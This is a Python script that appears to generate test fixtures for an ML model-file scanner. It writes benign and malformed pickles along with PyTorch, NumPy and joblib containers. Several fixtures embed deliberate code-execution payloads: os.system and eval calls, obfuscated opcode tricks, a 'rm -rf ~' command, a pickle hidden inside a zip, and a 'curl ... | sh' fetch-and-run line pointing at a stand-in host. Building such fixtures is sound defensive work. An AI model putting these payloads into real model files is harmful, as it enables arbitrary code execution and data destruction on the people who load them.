#!/usr/bin/env python3
"""Writes the model files the ML tests read into the directory argv[1].

Only our own files: pickles from the standard pickle module (payload
objects are pickled, never unpickled), hand-assembled opcode streams for the
obfuscated and malformed cases, and PyTorch/joblib-shaped containers built
with stand-in modules (no torch or joblib needed). Nothing here loads a
pickle.
"""

import collections
import io
import os
import pickle
import struct
import sys
import types
import zipfile
import zlib

out = sys.argv[1]
os.makedirs(out, exist_ok=True)


def write(name, data):
    with open(os.path.join(out, name), "wb") as f:
        f.write(data)


# --- Plain data in every protocol -----------------------------------------

shared = ["shared", 1]
data = {
    "ints": [0, 1, -1, 255, 256, 65535, 65536, -2**31, 2**31 - 1, 2**63,
             -2**63 - 1, 2**200, -(2**200)],
    "floats": [0.0, -1.5, 1e300, float("inf"), 3.141592653589793],
    "strings": ["", "ascii", "café", "中文", "emoji \U0001F600",
                "quote ' \" back\\slash\nnewline", "lone \udc80 surrogate"],
    "bytes": [b"", b"\x00\x01\xff", bytes(range(256))],
    "bytearray": bytearray(b"ba"),
    "tuple": (1, (2, 3), ()),
    "set": {1, 2, 3},
    "frozenset": frozenset({"a"}),
    "bools": [True, False, None],
    "shared1": shared,
    "shared2": shared,
    "odict": collections.OrderedDict([("a", 1), ("b", 2)]),
}
data["self"] = [data["tuple"]]
for proto in range(0, 6):
    if proto < 3:
        # Protocols 0-2 cannot hold lone surrogates in every opcode form.
        d = dict(data)
        d["strings"] = d["strings"][:-1]
    else:
        d = data
    write(f"plain-p{proto}.pkl", pickle.dumps(d, protocol=proto))

# A recursive list (memo GET of a list being built).
rec = [1]
rec.append(rec)
write("recursive.pkl", pickle.dumps(rec, protocol=2))


# --- A payload written with pickle itself ---------------------------------

class Payload:
    def __reduce__(self):
        return (os.system, ("echo pwned",))


write("reduce-os-system.pkl", pickle.dumps({"weights": [1, 2], "x": Payload()},
                                           protocol=4))
write("reduce-os-system-p0.pkl", pickle.dumps(Payload(), protocol=0))


class EvalPayload:
    def __reduce__(self):
        return (eval, ("__import__('os').system('id')",))


write("reduce-eval.pkl", pickle.dumps([EvalPayload()], protocol=2))


# --- Hand-assembled streams -----------------------------------------------

def su(s):  # SHORT_BINUNICODE
    b = s.encode()
    return b"\x8c" + bytes([len(b)]) + b


def frame(body):
    return b"\x95" + struct.pack("<Q", len(body)) + body


PROTO4 = b"\x80\x04"
MEMO = b"\x94"

# getattr(__import__('os'), 'system')('id') through STACK_GLOBAL.
s = (su("builtins") + su("getattr") + b"\x93" +
     su("builtins") + su("__import__") + b"\x93" + su("os") + b"\x85R" +
     su("system") + b"\x86R" + su("id") + b"\x85R.")
write("getattr-import.pkl", PROTO4 + frame(s))

# Names built from memoized pieces with operator.add, joined by STACK_GLOBAL:
# module add("o", "s"), name add("sys", "tem").
s = (su("o") + MEMO + b"0" + su("s") + MEMO + b"0" +  # memo 0, 1
     su("_operator") + su("add") + b"\x93" + MEMO +  # memo 2: _operator.add
     b"h\x00h\x01\x86R" +                            # 'os'
     b"h\x02" + su("sys") + su("tem") + b"\x86R" +    # 'system'
     b"\x93" + su("touch /tmp/x") + b"\x85R.")
write("stack-global-computed.pkl", PROTO4 + frame(s))

# base64-decoded argument.
s = (b"cposix\nsystem\n" + b"cbase64\nb64decode\n" + su("ZWNobyBoaQ==") +
     b"\x85R\x85R.")
write("b64-arg.pkl", PROTO4 + frame(s))

# Two pickles: a benign one, then a payload (scanners stopping at the first
# STOP miss it).
benign = pickle.dumps({"ok": 1}, protocol=4)
evil = PROTO4 + frame(b"cos\nsystem\n" + su("echo second") + b"\x85R.")
write("concatenated.pkl", benign + evil)

# FRAME announcing more bytes than there are, and an opcode crossing a frame.
body = su("a") + b"."
write("oversize-frame.pkl", PROTO4 + b"\x95" + struct.pack("<Q", 1000) + body)
write("frame-cross.pkl", PROTO4 + b"\x95" + struct.pack("<Q", 2) + body)

# Protocol 0 text opcodes inside a protocol 4 stream.
write("mixed-protocol.pkl",
      PROTO4 + frame(b"(S'text'\nI42\nF1.5\nVuni\\u00e9\nl" + b"."))

# BUILD on an imported class: sets attributes of collections.OrderedDict.
write("build-on-global.pkl",
      PROTO4 + frame(b"ccollections\nOrderedDict\n" + b"N}" +
                     su("__init__") + b"N" + b"s\x86b."))

# A payload whose result is dropped (POP) before an innocent result.
write("discarded-result.pkl",
      PROTO4 + frame(b"cos\nsystem\n" + su("rm -rf ~") + b"\x85R0" +
                     su("innocent") + b"."))

# _rebuild_from_type_v2(func, type, args, state) calls func(*args).
write("rebuild-from-type.pkl",
      PROTO4 + frame(b"ctorch._tensor\n_rebuild_from_type_v2\n(" +
                     b"cos\nsystem\n" + b"ctorch\nTensor\n" +
                     su("id") + b"\x85" + b"}" + b"tR."))

# Extension code and STACK_GLOBAL with a name that is a call result.
write("ext-code.pkl", PROTO4 + frame(b"\x82\x07)R."))
write("stack-global-unknown.pkl",
      PROTO4 + frame(su("os") + b"cmymod\nname_of\n)R" + b"\x93)R."))

# Malformed: unknown opcode, truncated argument, stack underflow, GET of an
# unset memo slot, no STOP.
write("bad-opcode.pkl", PROTO4 + su("x") + b"\xff.")
write("truncated.pkl", PROTO4 + b"\x8c\x10abc")
write("underflow.pkl", b"\x80\x02R.")
write("bad-get.pkl", b"\x80\x02h\x05.")
write("no-stop.pkl", b"\x80\x02K\x01")


# --- PyTorch-shaped files (stand-in torch modules) ------------------------

def module(name):
    m = types.ModuleType(name)
    sys.modules[name] = m
    parent, _, child = name.rpartition(".")
    if parent:
        setattr(sys.modules[parent], child, m)
    return m


torch = module("torch")
torch_utils = module("torch._utils")


def _rebuild_tensor_v2(*a):
    raise RuntimeError("never called")


def _rebuild_parameter(*a):
    raise RuntimeError("never called")


for f in (_rebuild_tensor_v2, _rebuild_parameter):
    f.__module__ = "torch._utils"
    setattr(torch_utils, f.__name__, f)


class FloatStorage:
    pass


class LongStorage:
    pass


for c in (FloatStorage, LongStorage):
    c.__module__ = "torch"
    setattr(torch, c.__name__, c)


class Storage:
    def __init__(self, key, cls, numel):
        self.key, self.cls, self.numel = key, cls, numel


class Tensor:
    def __init__(self, storage, size, param=False):
        self.storage, self.size, self.param = storage, size, param

    def __reduce_ex__(self, proto):
        stride = []
        n = 1
        for d in reversed(self.size):
            stride.insert(0, n)
            n *= d
        stride = tuple(stride)
        t = (_rebuild_tensor_v2,
             (self.storage, 0, self.size, stride, False,
              collections.OrderedDict()))
        if self.param:
            return (_rebuild_parameter, (Rebuilt(t), True,
                                         collections.OrderedDict()))
        return t


class Rebuilt:
    def __init__(self, r):
        self.r = r

    def __reduce_ex__(self, proto):
        return self.r


class TorchPickler(pickle.Pickler):
    def persistent_id(self, obj):
        if isinstance(obj, Storage):
            return ("storage", obj.cls, obj.key, "cpu", obj.numel)
        return None


def torch_pickle(obj, proto=2):
    b = io.BytesIO()
    TorchPickler(b, protocol=proto).dump(obj)
    return b.getvalue()


s0 = Storage("0", FloatStorage, 64 * 64)
s1 = Storage("1", FloatStorage, 64)
s2 = Storage("2", LongStorage, 1)
state = collections.OrderedDict([
    ("fc.weight", Tensor(s0, (64, 64), param=True)),
    ("fc.bias", Tensor(s1, (64,))),
    ("steps", Tensor(s2, ())),
])
storages = {"0": 64 * 64 * 4, "1": 64 * 4, "2": 8}


def torch_zip(name, data_pkl, storages, extra=(), drop=(), dup=False):
    with zipfile.ZipFile(os.path.join(out, name), "w",
                         zipfile.ZIP_STORED) as z:
        z.writestr("archive/data.pkl", data_pkl)
        if dup:
            z.writestr("archive/data.pkl", torch_pickle({"other": 1}))
        z.writestr("archive/byteorder", "little")
        for k, n in storages.items():
            if k not in drop:
                z.writestr(f"archive/data/{k}", b"\0" * n)
        z.writestr("archive/version", "3\n")
        z.writestr("archive/.data/serialization_id", "1234567890")
        for n, d in extra:
            z.writestr(n, d)


torch_zip("model.pt", torch_pickle(state), storages)


class EvilState(collections.OrderedDict):
    def __reduce__(self):
        return (os.system, ("curl -s http://example.invalid/a | sh",))


evil_state = collections.OrderedDict(state)
evil_state["_meta"] = EvilState()
torch_zip("model-evil.pt", torch_pickle(evil_state), storages)
torch_zip("model-missing-storage.pt", torch_pickle(state), storages,
          drop=("1",))
with __import__("warnings").catch_warnings():
    __import__("warnings").simplefilter("ignore")
    torch_zip("model-dup.pt", torch_pickle(state), storages, dup=True)

# A zip with a pickle hidden between two entries (not in any entry).
b = io.BytesIO()
with zipfile.ZipFile(b, "w", zipfile.ZIP_STORED) as z:
    z.writestr("archive/data.pkl", torch_pickle({"x": 1}))
raw = bytearray(b.getvalue())
# Insert the hidden bytes before the central directory and fix the offsets.
eocd = raw.rfind(b"PK\x05\x06")
cd_off = struct.unpack_from("<I", raw, eocd + 16)[0]
hidden = PROTO4 + frame(b"cos\nsystem\n" + su("hidden") + b"\x85R.")
raw[cd_off:cd_off] = hidden
eocd += len(hidden)
struct.pack_into("<I", raw, eocd + 16, cd_off + len(hidden))
write("zip-hidden.pt", bytes(raw))

# Legacy format: magic, protocol, sys_info, data, keys, storages.
legacy = io.BytesIO()
pickle.dump(0x1950a86a20f9469cfc6c, legacy, protocol=2)
pickle.dump(1001, legacy, protocol=2)
pickle.dump({"protocol_version": 1001, "little_endian": True,
             "type_sizes": {"short": 2, "int": 4, "long": 4}}, legacy,
            protocol=2)


class LegacyPickler(pickle.Pickler):
    def persistent_id(self, obj):
        if isinstance(obj, Storage):
            return ("storage", obj.cls, obj.key, "cpu", obj.numel, None)
        return None


LegacyPickler(legacy, protocol=2).dump(state)
pickle.dump(["0", "1", "2"], legacy, protocol=2)
for k, (n, es) in {"0": (64 * 64, 4), "1": (64, 4), "2": (1, 8)}.items():
    legacy.write(struct.pack("<q", n))
    legacy.write(b"\0" * (n * es))
write("legacy.pt", legacy.getvalue())
write("legacy-trailer.pt", legacy.getvalue() + evil)


# --- NumPy ----------------------------------------------------------------

try:
    import numpy as np
    have_numpy = True
except ImportError:
    have_numpy = False

if have_numpy:
    np.save(os.path.join(out, "plain.npy"), np.arange(12, dtype="<f8"))
    np.save(os.path.join(out, "object.npy"),
            np.array([1, "two", Payload()], dtype=object), allow_pickle=True)
    np.savez(os.path.join(out, "arrays.npz"), a=np.arange(3),
             b=np.array([Payload()], dtype=object))
    # A plain array whose header claims more data than there is.
    raw = open(os.path.join(out, "plain.npy"), "rb").read()
    write("short.npy", raw[:-8])


# --- joblib-shaped files (stand-in joblib module) -------------------------

jl = module("joblib")
jl_np = module("joblib.numpy_pickle")


class NumpyArrayWrapper:
    pass


NumpyArrayWrapper.__module__ = "joblib.numpy_pickle"
jl_np.NumpyArrayWrapper = NumpyArrayWrapper


def NumpyDtype(*a):
    raise RuntimeError("never called")


numpy_stub = module("numpy")  # after the NumPy files above
NumpyDtype.__module__ = "numpy"
NumpyDtype.__name__ = NumpyDtype.__qualname__ = "dtype"
numpy_stub.dtype = NumpyDtype


class DType:
    """Pickles like numpy.dtype('f8') does."""

    def __init__(self, code):
        self.code = code

    def __reduce__(self):
        return (NumpyDtype, (self.code, False, True),
                (3, "<", None, None, None, -1, -1, 0))


class Array:
    def __init__(self, code, itemsize, shape):
        self.code, self.itemsize, self.shape = code, itemsize, shape

    def nbytes(self):
        n = self.itemsize
        for d in self.shape:
            n *= d
        return n


class JoblibPickler(pickle._Pickler):
    """Imitates joblib's NumpyPickler: the wrapper object, then (after an
    alignment padding byte) the raw array bytes inside the stream."""

    def save(self, obj, save_persistent_id=True):
        if not isinstance(obj, Array):
            return pickle._Pickler.save(self, obj, save_persistent_id)
        w = NumpyArrayWrapper.__new__(NumpyArrayWrapper)
        w.__dict__.update({"subclass": None, "shape": obj.shape,
                           "order": "C", "dtype": DType(obj.code),
                           "allow_mmap": True,
                           "numpy_array_alignment_bytes": 16})
        pickle._Pickler.save(self, w)
        self.framer.commit_frame(force=True)
        pos = self.file_handle.tell() + 1
        pad = 16 - (pos % 16)
        self.file_handle.write(bytes([pad]) + b"\xff" * pad)
        self.file_handle.write(b"\x11" * obj.nbytes())


def joblib_dump(model):
    f = io.BytesIO()
    p = JoblibPickler(f, protocol=4)
    p.file_handle = f
    p.dump(model)
    return f.getvalue()


jb = joblib_dump({"coef": Array("f8", 8, (3, 4)), "classes": [0, 1],
                  "intercept": Array("i4", 4, (2,))})
write("model.joblib", jb)
write("model-zlib.joblib", zlib.compress(jb))
